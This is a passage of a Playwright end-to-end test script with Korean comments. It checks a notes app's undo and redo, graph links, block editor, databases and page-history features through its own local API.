      await p.locator(".nm input").fill(T("사과2")); await p.keyboard.press("Enter"); await until(async () => (await note(X))?.title === T("사과2"), 6000); await idle();
      const r1 = (await note(X))?.title;
      await p.keyboard.press(MODK + "+z"); await until(async () => (await note(X))?.title === T("사과"), 6000); await idle(); const r2 = (await note(X))?.title;
      await p.keyboard.press(MODK + "+Shift+z"); await until(async () => (await note(X))?.title === T("사과2"), 6000); await idle(); const r3 = (await note(X))?.title;
      await p.keyboard.press(MODK + "+z"); await until(async () => (await note(X))?.title === T("사과"), 6000); await idle(); const r4 = (await note(X))?.title;
      ok(nm.includes("이름 바꾸기") && nm.includes("연결 끊기 ▸") && r1 === T("사과2") && r2 === T("사과") && r3 === T("사과2") && r4 === T("사과"),
        `${tv} · Obsidian 이름 — 메뉴 ${nm} · ${r1} → ⌘Z ${r2} → ⌘⇧Z ${r3} → ⌘Z ${r4}`);

      // 5) 연결 ⌘Z / ⌘⇧Z · 선 우클릭 → 연결 끊기 → ⌘Z
      step = "5 연결 되돌리기";
      await tap(await nodeAt(T("사과"))); await sleep(450); await tap(await nodeAt(T("구름"))); await until(async () => bodyHas(X, T("구름")), 6000); await idle();
      const l1 = await bodyHas(X, T("구름"));
      await p.keyboard.press(MODK + "+z"); await until(async () => !(await bodyHas(X, T("구름"))) && !(await linked(X, Z)), 6000); await idle(); const l2 = await bodyHas(X, T("구름")), l2d = await linked(X, Z);
      await p.keyboard.press(MODK + "+Shift+z"); await until(async () => (await bodyHas(X, T("구름"))) && (await linked(X, Z)), 6000); await idle(); const l3 = await bodyHas(X, T("구름"));
      // 선이 제자리에 멈출 때까지 (가운데 자리가 0.5px 안에서 그대로)
      const midNow = () => p.evaluate(([a, b]) => { const c = document.querySelector(".og-c"), r = c.getBoundingClientRect(), l = c.__links().find((l) => l.w >= 1 && ((l.s === a && l.t === b) || (l.s === b && l.t === a))); return l && { x: r.left + (l.x1 + l.x2) / 2, y: r.top + (l.y1 + l.y2) / 2 }; }, [X, Z]);
      let mid = null; for (let i = 0, a = null; i < 60; i++) { const b = await midNow(); if (a && b && Math.hypot(a.x - b.x, a.y - b.y) < 0.5) { mid = b; break; } a = b; mid = b; await sleep(150); }
      const em = mid ? await menuAt(mid.x, mid.y) : "(선 없음)";
      if (em.includes("연결 끊기")) await p.click('.cm [data-k="cut"]'); else await p.keyboard.press("Escape");
      await until(async () => !(await bodyHas(X, T("구름"))) && !(await linked(X, Z)), 6000); await idle(); const l4 = await bodyHas(X, T("구름"));
      await p.keyboard.press(MODK + "+z"); await until(async () => bodyHas(X, T("구름")), 6000); await idle(); const l5 = await bodyHas(X, T("구름"));
      ok(l1 && !l2 && !l2d && l3 && /연결 끊기/.test(em) && !l4 && l5, `${tv} · Obsidian 연결 되돌리기 — 연결 ${l1} · ⌘Z 끊김 ${!l2} · ⌘⇧Z 다시 ${l3} · 선 우클릭 "${em}" → 끊김 ${!l4} · ⌘Z 다시 ${l5}`);

      // 6) 지우기 → 5초 뒤 서버에서 지워짐(하위는 한 칸 위로) → ⌘Z 로 되살리기 (같은 제목 · 부모 · 하위가 다시 그 밑으로)
      step = "6 지운 뒤 되살리기"; const za = await nodeAt(T("구름"));
      await menuAt(za.x, za.y); await p.click('.cm [data-k="del"]'); await until(async () => !(await note(Z)), 10000); await idle(); // 5초 되돌리기 창이 지나면 서버에서 지워져요
      const zGone = !(await note(Z)), zkUp = (await note(ZK))?.parent_id;
      await p.keyboard.press(MODK + "+z"); await until(async () => (await idOf(T("구름"))) && (await note(ZK))?.parent_id !== R, 6000); await idle();
      const Z2 = await idOf(T("구름")), z2 = Z2 ? await note(Z2) : null, zkBack = (await note(ZK))?.parent_id;
      await p.keyboard.press(MODK + "+Shift+z"); await until(async () => !(await idOf(T("구름"))), 6000); await idle();
      const z3 = !(await idOf(T("구름")));
      await p.keyboard.press(MODK + "+z"); await until(async () => { const id = await idOf(T("구름")); return id && (await note(id))?.parent_id === R && (await note(ZK))?.parent_id === id; }, 6000); await idle();
      const Z3 = await idOf(T("구름"));
      ok(zGone && zkUp === R && Z2 && Z2 !== Z && z2?.parent_id === R && zkBack === Z2 && z3 && !!Z3 && !errs.length,
        `${tv} · Obsidian 지운 뒤 ⌘Z — 서버에서 지워짐 ${zGone} (하위는 위로 ${zkUp === R}) · 되살림 ${!!Z2} (새 id ${Z2 !== Z}) · 부모 ${z2?.parent_id === R} · 하위 다시 밑으로 ${zkBack === Z2} · ⌘⇧Z 다시 지움 ${z3} · ⌘Z 또 되살림 ${!!Z3}${errs.length ? " — " + errs[0] : ""}`);

      // 7) Dock 의 Obsidian 아이콘을 다시 누르면 한 칸 위: 노트 → 그 그래프 층 → 부모 층 → … → 맨 위 그대로
      if (w > 600) {
        step = "7 Dock 한 칸 위";
        await go("#/notes/" + ZK, 2500);
        const dock = 'a.rail-btn[data-nav="brain"]', trail = [];
        for (let i = 0; i < 5; i++) { await p.click(dock); await sleep(1500); trail.push(await p.evaluate(() => location.hash)); }
        const want = ["#/brain/" + Z3, "#/brain/" + R, "#/brain/" + aiDev, "#/brain", "#/brain"];
        ok(trail.join() === want.join(), `${tv} · Dock 한 칸 위 — ${trail.map((h) => h.replace(/^#\/brain\/?/, "") ? "층" : "맨 위").join(" → ")} (${trail.join() === want.join() ? "맞음" : trail.join(" , ")})`);
      }
    } catch (e) { ok(false, `${tv} · Obsidian (${step}) — ${String(e.message).split("\n")[0]}`); }

    });
    // ---------- ㉓ 관계 종류 (2026-10-24, scripts/e2e-onto.mjs) — 연결 → '어떤 관계예요?' → 예시 → 색 선 · 선 우클릭 관계 바꾸기 · AI 제안함 · 새 노트 자리 칩 ----------
    await sec("onto", async () => {
    errs = [];
    await introSeen(); await ontoE2E({ p, ctx, go, ok, tv, w, BASE, H, getErrs: () => errs, shots: process.env.SHOTS || null });
    });
    // ---------- 눈에 보이는 손짓 (2026-11, scripts/e2e-gest.mjs) — ⋯ 칸 메뉴 (노트 · Brain · 계획표 · 체크리스트 · 보드) · ? 단축키 창 ----------
    await sec("gest", async () => {
    errs = [];
    await gestE2E({ p, ctx, go, ok, tv, w, BASE, H, getErrs: () => errs });
    });
    await sec("board", async () => {
    await boardE2E({ p, ctx, go, ok, tv, w, BASE, H, getErrs: () => errs, shots: process.env.SHOTS || null }); // ㉖ 할 일 보드

    });
    // ---------- ㉙ Dock 의 두 집 (2026-11-17, scripts/e2e-homes.mjs) — Plan · Obsidian 탭 줄 · 서로 한 번에 · Dock 불 · 360px 한 줄 · 옛 주소 ----------
    await sec("homes", async () => {
    errs = [];
    await homesE2E({ p, go, ok, tv, w, h, getErrs: () => errs });
    });
    // ---------- ㉝ 계획 AI — 내 패턴으로 짜기 (2026-12-04, scripts/e2e-planner.mjs) — 첫 화면의 패턴 · 초안 카드 · '내일 계획 짜줘' 는 AI 없이 바로 · 내일 계획에 넣기 ----------
    await sec("planner", async () => {
    errs = [];
    await plannerE2E({ p, ctx, go, ok, tv, w, BASE, H, getErrs: () => errs });
    });
    // ---------- ㉞ 반복 일정 (2026-12-07, scripts/e2e-routines.mjs) — 반복 탭에서 만들기 · 시간표 ↻ · 우클릭 '매주 반복으로' · 끄기 · 지우기 ----------
    await sec("routines", async () => {
    errs = [];
    await routinesE2E({ p, ctx, go, ok, tv, w, BASE, H, getErrs: () => errs });
    });
    // ---------- ㉟ 폰 모던 글래스 (2026-12-07, scripts/e2e-phone-glass.mjs) — Dock 5칸 + 더보기 격자 · 시간표 요약 카드 · 글자 일곱 단계 · 컴퓨터는 그대로 ----------
    await sec("phone-glass", async () => {
    errs = [];
    await phoneGlassE2E({ p, ctx, go, ok, tv, w, BASE, H, getErrs: () => errs });
    });
    // ---------- ㊱ 폰 손맛 · 불편 고치기 (2026-12-07, scripts/e2e-phone-touch.mjs) — 입력칸 16px 이상 · 작은 버튼 44px 누름 칸 · 토스트 밀어서 닫기 ----------
    await sec("phone-touch", async () => {
    errs = [];
    await phoneTouchE2E({ p, ctx, go, ok, tv, w, BASE, H, getErrs: () => errs });
    });
    // ---------- ㊲ 주간 리포트 (2026-12-08, scripts/e2e-report.mjs) — 목표 → 리포트 · ◀ 지난주 · 요약 · 날마다(50개 날 쪽 나눔) · MD 다운로드 · 인쇄는 종이만 ----------
    await sec("report", async () => {
    errs = [];
    await reportE2E({ p, ctx, go, ok, tv, w, BASE, H, getErrs: () => errs });
    });
    // ---------- ㉛ 입장 화면 리퀴드 글래스 (2026-11-20, js/liquid-glass.js) — Chromium 에선 굴절 필터가 켜지고 변위 지도가 알약 크기, 반사광이 손가락을 따라가요 · 프리즘 띠 없음 ----------
    if (tv === "컴퓨터") await sec("gate-glass", async () => {
      const gc = await browser.newContext({ viewport: { width: 1300, height: 860 }, serviceWorkers: "block" }); const gp = await gc.newPage();
      try {
        await gp.goto(BASE + "/#/settings"); await gp.waitForSelector("#pill", { timeout: 10000 }); await sleep(600);
        const a = await gp.evaluate(() => { const pl = document.querySelector("#pill"), m = document.querySelector("#lg-map"); return { on: pl.classList.contains("lg-on"), bf: getComputedStyle(pl).backdropFilter, mw: +m?.getAttribute("width"), pw: Math.round(pl.offsetWidth), map: (m?.getAttribute("href") || "").startsWith("data:image/png"), la: pl.style.getPropertyValue("--la"), prism: !!document.querySelector(".gate-prism") }; });
        const r = await gp.locator("#pill").boundingBox(); await gp.mouse.move(r.x + r.width - 10, r.y + r.height / 2); await sleep(200);
        const la2 = await gp.evaluate(() => document.querySelector("#pill").style.getPropertyValue("--la"));
        // 2026-11-20: 애플 Liquid Glass 처럼 절제 — 프리즘 띠 없음, 반사광 방향(--la)만 손가락을 따라가요
        ok(a.on && /url\(/.test(a.bf) && a.map && a.mw === a.pw && la2 !== a.la && !a.prism, `${tv} · 입장 화면 유리 — 굴절 ${a.on} (${a.bf.slice(0, 26)}) · 변위 지도 ${a.mw}/${a.pw}px · 반사광 ${a.la} → ${la2} · 프리즘 띠 ${a.prism}`);
      } finally { await gc.close(); }
    });
    // ---------- ㉚ 폰 세로로도 (2026-11-18, scripts/e2e-portrait.mjs) — 하루 일정 카드 안 · 시간표 폭 · 뉴스레터 메뉴 모두 보임 · 일기 1년 표가 고른 날 쪽 ----------
    if (tv === "폰") await sec("portrait", async () => {
    errs = [];
    await portraitE2E({ p, go, ok, tv });
    });
    // ---------- ㉔ 화면 꾸미기 (2026-10-24, scripts/e2e-theme.mjs) — 기본값은 예전 그대로 · 강조 색 · 배경화면 · 투명도 줄이기 바로 적용 · 계정 저장 · 409 · 기본으로 ----------
    await sec("theme", async () => {
    errs = [];
    await themeE2E({ p, ctx, go, ok, tv, w, BASE, H, getErrs: () => errs, shots: process.env.SHOTS || null });
    });
    // ---------- ㉕ 집중 섬 (2026-10-24, scripts/e2e-island.mjs) — Dock ⏱ 시작 · 두 화면 · +5분 · 일시정지 · Esc · 띠 겹침 없음 · 멈추기 · 끝 ----------
    await sec("island", async () => {
    errs = [];
    await islandE2E({ p, go, ok, tv, w, getErrs: () => errs, shots: process.env.SHOTS || null });
    });
    // ---------- ㉘ 읽기 쉬움 · 초점 테 · 가벼운 움직임 (2026-11-16, scripts/e2e-read.mjs) — 11px 아래 글자 없음 · 본문 12.5px · 작은 글 대비 · 홈 Tab 초점 테 · 화면 바꿀 때 blur 없음 ----------
    for (const part of ["type", "focus", "motion"]) await sec("read-" + part, async () => { await readE2E({ p, go, ok, tv, part, shots: process.env.SHOTS || null }); });
    // ---------- ㉗ 노트 사진 · 파일 (2026-10-26, scripts/e2e-notefiles.mjs) — 끌어다 놓기 PNG · 붙여 넣기 txt · PDF 미리보기 · ⌘Z · 25MB 알림 · 다시 열기 ----------
    await sec("note-files", async () => {
    await noteFilesE2E({ p, ctx, ok, tv, BASE, H });

    });
    // ---------- ⑫-b 단 나누기 · 수식 — 끝에 끌어 놓기 → 2단, "/2 columns", "/equation" KaTeX, 글 속 $..$ (2026-10-14) ----------
    await sec("columns-math", async () => {
    try {
      errs = [];
      const P = (id, text) => ({ id, type: "paragraph", text, props: {}, children: [] });
      const doc = { v: 1, blocks: [P("b_cl", "Left side"), P("b_cr", "Right side"), P("b_cm", "area $a^2$ here"), P("b_ce", "")] };
      const cn = (await (await ctx.request.post(BASE + "/api/notes", { headers: H, data: { title: "검사 단 " + tv, blocks: doc } })).json()).note.id;
      await go("#/notes/" + cn, 2200);
      await p.evaluate(() => { const b = [...document.querySelectorAll('[data-mode="block"]')][0]; if (b && b.getAttribute("aria-selected") !== "true") b.click(); });
      await p.waitForSelector('.nb[data-id="b_cl"]', { timeout: 8000 });
      const inl = await p.waitForSelector('.nb[data-id="b_cm"] .nb-math .katex', { timeout: 15000 }).then(() => true, () => false);
      const box = await p.locator('.nb[data-id="b_cl"] > .nb-row').boundingBox();
      await p.hover('.nb[data-id="b_cr"] > .nb-row'); const hb = await p.locator('.nb[data-id="b_cr"] .nb-handle').boundingBox();
      await p.mouse.move(hb.x + hb.width / 2, hb.y + hb.height / 2); await p.mouse.down();
      await p.mouse.move(box.x + box.width / 2, box.y + box.height / 2, { steps: 5 }); await p.mouse.move(box.x + box.width - 6, box.y + box.height / 2, { steps: 5 }); await p.mouse.up().catch(() => {});
      await sleep(300);
      const dragCols = await p.evaluate(() => [...document.querySelectorAll(".nb-columns .nb-col")].map((c) => [...c.querySelectorAll(".nb-text")].map((t) => t.textContent.trim()).join(" ")).join("|"));
      await p.click('.nb[data-id="b_ce"] .nb-text'); await p.keyboard.type("/2 col"); await sleep(200);
      const cm = await p.evaluate(() => !!document.querySelector('.nb-menu [data-type="columns2"]'));
      await p.keyboard.press("Enter"); await sleep(200);
      await p.keyboard.type("/equation"); await sleep(200); await p.keyboard.press("Enter");
      await p.waitForSelector(".nb-eqsrc", { timeout: 3000 }).catch(() => {});
      await p.keyboard.type("\\frac{a}{b}"); await sleep(200);
      const live = await p.waitForSelector(".nb-eq .katex", { timeout: 15000 }).then(() => true, () => false);
      await p.keyboard.press("Enter"); await sleep(1500);
      const stack = await p.evaluate(() => { const g = document.querySelector(".nb-cols"); return g ? getComputedStyle(g).gridTemplateColumns.split(" ").length : 0; });
      const vw = await p.evaluate(() => innerWidth);
      const sv = (await (await ctx.request.get(BASE + "/api/notes/" + cn)).json()).note;
      const sb = JSON.parse(sv.blocks || "{}").blocks || [];
      const cols = sb.filter((b) => b.type === "columns");
      const eqIn = cols.some((c) => c.children.some((k) => k.children.some((x) => x.type === "equation" && x.props.expr === "\\frac{a}{b}")));
      ok(inl && /Left side\|Right side/.test(dragCols) && cm && live && cols.length === 2 && eqIn && sv.body.includes("$$\\frac{a}{b}$$") && sv.body.includes("$a^2$") && /Left side\s+Right side/.test(sv.body) && (vw < 600 ? stack === 1 : stack === 2) && !errs.length,
        `${tv} · 단 · 수식 — 글 속 수식 ${inl} · 끌기 ${dragCols} · "/2 columns" ${cm} · 수식 미리보기 ${live} · 저장 ${sb.map((b) => b.type).join(",")} · 수식 ${eqIn} · 폭 ${vw} 단 ${stack}${errs.length ? " — " + errs[0] : ""}`);
    } catch (e) { ok(false, `${tv} · 단 · 수식 — ${String(e.message).split("\n")[0]}`); }

    });
    // ---------- ⑫ 블록 편집기 — 토글 접기 · "/" 로 콜아웃 · 보드에서 끌면 상태가 바뀌어요 (2026-10-13) ----------
    await sec("block-editor", async () => {
    try {
      errs = [];
      const doc = { v: 1, blocks: [{ id: "b_tg1", type: "toggle", text: "Fold me", props: {}, children: [{ id: "b_in1", type: "paragraph", text: "hidden inside", props: {}, children: [] }] }, { id: "b_p1", type: "paragraph", text: "", props: {}, children: [] }] };
      const bn = (await (await ctx.request.post(BASE + "/api/notes", { headers: H, data: { title: "검사 블록 " + tv, blocks: doc } })).json()).note.id;
      await go("#/notes/" + bn, 2200);
      await p.evaluate(() => { const b = [...document.querySelectorAll('[data-mode="block"]')][0]; if (b && b.getAttribute("aria-selected") !== "true") b.click(); });
      await p.waitForSelector('.nb[data-id="b_tg1"] .nb-tg', { timeout: 8000 });
      const vis = () => p.evaluate(() => !!document.querySelector('.nb[data-id="b_in1"]'));
      const v0 = await vis(); await p.click('.nb[data-id="b_tg1"] .nb-tg'); const v1 = await vis(); await p.click('.nb[data-id="b_tg1"] .nb-tg'); const v2 = await vis();
      await p.click('.nb[data-id="b_p1"] .nb-text'); await p.keyboard.type("/callout"); await sleep(200);
      const menuOk = await p.evaluate(() => !!document.querySelector('.nb-menu [data-type="callout"]'));
      await p.keyboard.press("Enter"); await p.keyboard.type("Hello callout");
      for (let i = 0; i < 7; i++) await p.keyboard.press("Shift+ArrowLeft");
      await p.waitForSelector(".nb-tb", { timeout: 3000 }).catch(() => {});
      await p.click('.nb-tb [data-f="b"]').catch(() => {}); await sleep(1500);
      const saved = await (await ctx.request.get(BASE + "/api/notes/" + bn)).json();
      const sb = JSON.parse(saved.note.blocks || "{}").blocks || [];
      ok(v0 !== v1 && v1 !== v2 && menuOk && sb.some((b) => b.type === "callout" && /Hello \*\*callout\*\*/.test(b.text)) && /\[!note\]/.test(saved.note.body) && !errs.length,
        `${tv} · 블록 — 토글 ${v0}→${v1}→${v2} · "/" 메뉴 ${menuOk} · 콜아웃 저장 ${sb.map((b) => b.type).join(",")}${errs.length ? " — " + errs[0] : ""}`);
      { // 빈 토글 안으로 표 끌어 넣기 · 끌기 그림 정리 · 상자 선택 → Delete → ⌘Z (2026-10-26)
        const Q = (id, type, text, props = {}, children = []) => ({ id, type, text, props, children });
        const dd = { v: 1, blocks: [Q("d_tg", "toggle", "Empty one"), Q("d_tb", "table", "", { rows: [["a", "b"], ["c", "d"]] }), Q("d_p1", "paragraph", "one"), Q("d_p2", "paragraph", "two"), Q("d_p3", "paragraph", "three")] };
        const dn = (await (await ctx.request.post(BASE + "/api/notes", { headers: H, data: { title: "검사 끌기 " + tv, blocks: dd } })).json()).note.id;
        await go("#/notes/" + dn, 2200);
        await p.evaluate(() => { const b = [...document.querySelectorAll('[data-mode="block"]')][0]; if (b && b.getAttribute("aria-selected") !== "true") b.click(); });
        await p.waitForSelector('.nb[data-id="d_tg"] .nb-tg', { timeout: 8000 });
        await p.click('.nb[data-id="d_tg"] .nb-tg'); await p.waitForSelector('.nb[data-id="d_tg"] .nb-empty-kid', { timeout: 3000 });
        const drag = async (src, tsel, dx, fy = 0.5) => { // fy: 대상 칸 안 세로 위치 (0 = 맨 위) — 한가운데(0.5)는 앞 · 뒤의 경계라 글꼴 높이에 따라 뒤집혀요
          await p.hover(`.nb[data-id="${src}"] > .nb-row`); const hb = await p.locator(`.nb[data-id="${src}"] .nb-handle`).boundingBox(); const bx = await p.locator(tsel).boundingBox();
          await p.mouse.move(hb.x + hb.width / 2, hb.y + hb.height / 2); await p.mouse.down();
          await p.mouse.move(bx.x + dx, bx.y + bx.height * fy, { steps: 8 }); await p.mouse.up().catch(() => {}); await sleep(300);
        };
        const parentOf = (id) => p.evaluate((id) => document.querySelector(`.nb[data-id="${id}"]`)?.parentElement.closest(".nb")?.dataset.id || "", id);
        await drag("d_tb", '.nb[data-id="d_tg"] .nb-empty-kid', 12);
        const inTg = await parentOf("d_tb"), ghost = await p.evaluate(() => document.querySelectorAll(".dragging, .nb-drop").length);
        await drag("d_p3", '.nb[data-id="d_p1"] > .nb-row', 60, 0.3); // 보통 순서 바꾸기 (위쪽 반 → 앞에)
        const order = await p.evaluate(() => [...document.querySelectorAll(".nb-doc > .nb")].map((x) => x.dataset.id).join(","));
        // 상자 선택: 글 바깥(편집기 왼쪽 여백)에서 끌어 두 문단을 덮기
        await p.evaluate(() => document.querySelector('.nb[data-id="d_p1"]')?.scrollIntoView({ block: "center" })); await sleep(150); // 폰: 문단이 Dock 밑에 깔리지 않게 (사람처럼 보이게 올린 뒤 골라요)
        const r1 = await p.locator('.nb[data-id="d_p1"] > .nb-row').boundingBox(), r2 = await p.locator('.nb[data-id="d_p2"] > .nb-row').boundingBox(), hr = await p.locator(".nb-doc").boundingBox();
        const hd = await p.locator('.nb[data-id="d_p1"] .nb-handle').boundingBox().catch(() => null), sx = Math.min(hr.x - 12, hd && hd.width ? hd.x - 4 : hr.x - 12); // 글 바깥 여백 = 끌기 손잡이보다 왼쪽 (손잡이에서 누르면 블록 끌기예요)
        await p.mouse.move(sx, r1.y + 2); await p.mouse.down(); await p.mouse.move(hr.x + 40, r2.y + r2.height - 2, { steps: 6 }); await p.mouse.up();
        const pickedN = await p.evaluate(() => [...document.querySelectorAll(".nb-picked")].map((x) => x.dataset.id).join(","));
        await p.keyboard.press("Delete"); await sleep(200);
        const gone = await p.evaluate(() => !document.querySelector('.nb[data-id="d_p1"]') && !document.querySelector('.nb[data-id="d_p2"]'));
        await p.keyboard.press(process.platform === "darwin" ? "Meta+z" : "Control+z"); await sleep(200);
        const back = await p.evaluate(() => !!document.querySelector('.nb[data-id="d_p1"]') && !!document.querySelector('.nb[data-id="d_p2"]'));
        ok(inTg === "d_tg" && !ghost && order === "d_tg,d_p3,d_p1,d_p2" && pickedN === "d_p1,d_p2" && gone && back && !errs.length,
          `${tv} · 블록 끌기 · 상자 선택 — 빈 토글 안 ${inTg || "없음"} · 남은 끌기 표시 ${ghost} · 순서 ${order} · 상자 ${pickedN} · 지움 ${gone} · ⌘Z ${back}${errs.length ? " — " + errs[0] : ""}`);
        await p.goto("about:blank");
      }
      // "@" 멘션 → [[페이지]] 링크 · 그 페이지 아래 백링크 (제목 형광펜)
      const tgt = (await (await ctx.request.post(BASE + "/api/notes", { headers: H, data: { title: "검사대상" + tv, body: "x" } })).json()).note.id;
      await p.goto("about:blank"); await go("#/notes/" + bn, 2200);
      await p.click('.nb[data-id="b_p1"] .nb-text').catch(() => {});
      const last = p.locator(".nb-doc > .nb").last().locator(".nb-text").first();
      await last.click(); await p.keyboard.press("End"); await p.keyboard.press("Enter"); await p.keyboard.type("see @검사대상" + tv); await sleep(300);
      const atMenu = await p.evaluate(() => [...document.querySelectorAll(".suggest button")].map((b) => b.textContent).join("|") + " / " + document.activeElement?.className + ":" + document.activeElement?.innerText + " / " + location.hash);
      await p.keyboard.press("Enter"); await sleep(1500);
      const s2 = await (await ctx.request.get(BASE + "/api/notes/" + bn)).json();
      await go("#/notes/" + tgt, 2200);
      const bl = await p.evaluate(() => ({ cnt: document.querySelector("#bl-count")?.textContent || "", mark: document.querySelector("#ed-back-list mark")?.textContent || "" }));
      ok(new RegExp("\\[\\[검사대상" + tv + "\\]\\]").test(s2.note.body) && /1 backlink/.test(bl.cnt) && bl.mark === "검사대상" + tv, `${tv} · "@" 멘션 → 링크 · 백링크 ${bl.cnt} · 형광펜 ${bl.mark} (메뉴 ${atMenu.slice(0, 60)})`);
      const dbn = (await (await ctx.request.post(BASE + "/api/notes", { headers: H, data: { title: "검사 DB " + tv, kind: "database" } })).json()).note.id;
      const row = (await (await ctx.request.post(BASE + "/api/notes", { headers: H, data: { title: "검사 카드 " + tv, parent_id: dbn, props: { status: "시작 전" } } })).json()).note.id;
      const row2 = (await (await ctx.request.post(BASE + "/api/notes", { headers: H, data: { title: "검사 카드2 " + tv, parent_id: dbn, props: { status: "시작 전" } } })).json()).note.id;
      await go("#/notes/" + dbn, 2200);
      await p.waitForSelector(".db-tabs", { timeout: 8000 });
      const tableOk = await p.evaluate(() => !!document.querySelector(".db-table .db-pill.st"));
      await p.evaluate(() => [...document.querySelectorAll(".db-tabs [data-view]")].find((b) => /Board/.test(b.textContent))?.click());
      await p.waitForSelector(`.db-card[data-row="${row}"]`, { timeout: 8000 });
      await p.dragAndDrop(`.db-card[data-row="${row}"]`, '.db-col[data-group="완료"]'); await sleep(1200);
      const rp = JSON.parse((await (await ctx.request.get(BASE + "/api/notes/" + row)).json()).note.props || "{}");
      const cnt = await p.evaluate(() => document.querySelector('.db-col[data-group="완료"] .db-count')?.textContent);
      await p.screenshot({ path: `${process.env.SHOTS || "/tmp"}/e2e-board-${w}.png` }).catch(() => {});
      ok(tableOk && rp.status === "완료" && cnt === "1", `${tv} · DB — 표 상태 알약 ${tableOk} · 보드 끌기 → ${rp.status} (완료 ${cnt})`);
      // 손가락 끌기: 길게 눌러 들고 → 다른 열에 놓기 (pointer 이벤트, pointerType touch)
      await p.evaluate(async (rid) => {
        const c = document.querySelector(`.db-card[data-row="${rid}"]`), t = document.querySelector('.db-col[data-group="진행 중"]');
        const a = c.getBoundingClientRect(), b = t.getBoundingClientRect(), ev = (type, x, y) => c.dispatchEvent(new PointerEvent(type, { bubbles: true, cancelable: true, pointerId: 7, pointerType: "touch", clientX: x, clientY: y }));
        ev("pointerdown", a.x + 10, a.y + 10); await new Promise((r) => setTimeout(r, 550));
        ev("pointermove", b.x + 20, b.y + 30); ev("pointerup", b.x + 20, b.y + 30);
      }, row2);
      await sleep(1200);
      const rp2 = JSON.parse((await (await ctx.request.get(BASE + "/api/notes/" + row2)).json()).note.props || "{}");
      // 필터: 표 보기에서 Filter → + Add filter → 상태 = 완료 → 한 줄만
      await p.evaluate(() => [...document.querySelectorAll(".db-tabs [data-view]")].find((b) => /Table/.test(b.textContent))?.click());
      await p.waitForSelector(".db-table", { timeout: 8000 });
      await p.click("[data-add-filter]"); await p.click('.db-pop [data-p="status"]'); await p.click('.db-pop [data-fopt="완료"]'); await sleep(1200);
      const shown = await p.evaluate(() => document.querySelectorAll(".db-table tr[data-row]").length);
      const listed = await (await ctx.request.get(BASE + "/api/notes")).json();
      ok(rp2.status === "진행 중" && shown === 1 && !listed.notes.some((n) => n.id === row2), `${tv} · DB — 손가락 끌기 → ${rp2.status} · 필터 후 ${shown}줄 · 행은 왼쪽 목록에서 숨김`);
    } catch (e) { ok(false, `${tv} · 블록 편집기 — ${String(e.message).split("\n")[0]}`); }

    });
    // ---------- ⑫-b 페이지 기록 — 두 번 고치고(강제 기록) Page history 에서 되돌리면 내용이 그때로 (2026-10-14) ----------
    await sec("page-history", async () => {
    try {
      errs = [];
      const blk = (t) => ({ v: 1, blocks: [{ id: "b_h1", type: "paragraph", text: t, props: {}, children: [] }] });
      const hn = (await (await ctx.request.post(BASE + "/api/notes", { headers: H, data: { title: "검사 기록 " + tv, blocks: blk("첫 버전 " + tv) } })).json()).note.id;
      const put = async (t) => ctx.request.put(BASE + "/api/notes/" + hn, { headers: H, data: { blocks: blk(t), snapshot: true } });
      await put("둘째 버전 " + tv); await put("셋째 버전 " + tv);
      const vs = (await (await ctx.request.get(BASE + "/api/notes/" + hn + "/versions")).json()).versions || [];
      await go("#/notes/" + hn, 2200);
      await p.click("#ed-hist"); await p.waitForSelector(".vh-item", { timeout: 6000 });
      const first = vs.find((v) => v.size && v === vs.at(-1)); // 가장 오래된 기록 = 첫 버전
      await p.click(`.vh-item[data-vid="${first.id}"]`); await p.waitForSelector(".vh-doc .nb", { timeout: 6000 });
      const prev = await p.evaluate(() => document.querySelector(".vh-doc")?.innerText || "");
      await p.click("[data-restore]"); await p.click("[data-yes]"); await sleep(1500);
      const after = await (await ctx.request.get(BASE + "/api/notes/" + hn)).json();
      const shown = await p.evaluate(() => document.querySelector("#ed-blocks")?.innerText || "");
      const vs2 = (await (await ctx.request.get(BASE + "/api/notes/" + hn + "/versions")).json()).versions || [];
      ok(vs.length === 2 && /\+\d+ \/ −\d+ chars/.test(vs[0].summary) && prev.includes("첫 버전") && after.note.body.includes("첫 버전 " + tv) && shown.includes("첫 버전") && vs2.length === 3 && !(await p.$(".vh-panel")) && !errs.length,
        `${tv} · 페이지 기록 — 기록 ${vs.length}→${vs2.length} · 미리보기 "${prev.slice(0, 20)}" · 되돌린 뒤 "${shown.slice(0, 20)}"${errs.length ? " — " + errs[0] : ""}`);
    } catch (e) { ok(false, `${tv} · 페이지 기록 — ${String(e.message).split("\n")[0]}`); }
    await sleep(2100); // 되돌린 뒤 받은 노트 목록이 SW 의 2초 "갓 받은 답" 창을 벗어나게 (다음 DB 검사가 새 목록을 받도록)

    });
    // ---------- ⑬ 데이터베이스 — 필터로 줄이기 · 묶기 · 달력에서 날짜 옮기기 (컴퓨터는 마우스, 폰은 길게 눌러 끌기) ----------
    await sec("db-filter-cal", async () => {
    try {
      errs = [];
      const shot = (n) => p.screenshot({ path: `${process.env.SHOTS || "/tmp"}/e2e-${n}-${w}.png` }).catch(() => {});
      const today = new Date(Date.now() + 9 * 3600e3).toISOString().slice(0, 10), mon = today.slice(0, 7);
      // 옮길 카드는 오늘 바로 옆날(같은 달) — 예전엔 늘 2일이라, 달 끝 무렵이면 오늘 칸이 화면 아래(끌기 중엔 스크롤이 안 돼요)에 있어서 날짜 따라 실패했어요 (2026-10-26)
      const other = today.endsWith("-01") ? mon + "-02" : new Date(Date.parse(today) - 864e5).toISOString().slice(0, 10);
      const dbn = (await (await ctx.request.post(BASE + "/api/notes", { headers: H, data: { title: "검사 필터 DB " + tv, kind: "database" } })).json()).note.id;
      const mkRow = async (title, props) => (await (await ctx.request.post(BASE + "/api/notes", { headers: H, data: { title: title + " " + tv, parent_id: dbn, props } })).json()).note.id;
      await mkRow("필터 하나", { status: "완료", date: today, tags: ["math"] });
      await mkRow("필터 둘", { status: "진행 중", date: today, tags: ["eng"] });
      const r3 = await mkRow("필터 셋", { status: "시작 전", date: other, tags: ["math", "eng"] });
      await go("#/notes/" + dbn, 2200);
      await p.waitForSelector(".db-table", { timeout: 8000 });
      const before = await p.locator(".db-table tbody tr").count();
      const listed = await p.evaluate(() => [...document.querySelectorAll("#nl .nt")].map((x) => x.textContent).join("|"));
      await p.click("[data-add-filter]"); await p.click('.db-pop [data-p="status"]'); await p.click('.db-pop [data-fopt="완료"]'); await sleep(1200);
      const after = await p.locator(".db-table tbody tr").count();
      const sv = JSON.parse((await (await ctx.request.get(BASE + "/api/notes/" + dbn)).json()).note.db).views[0];
      await shot("db-filter");
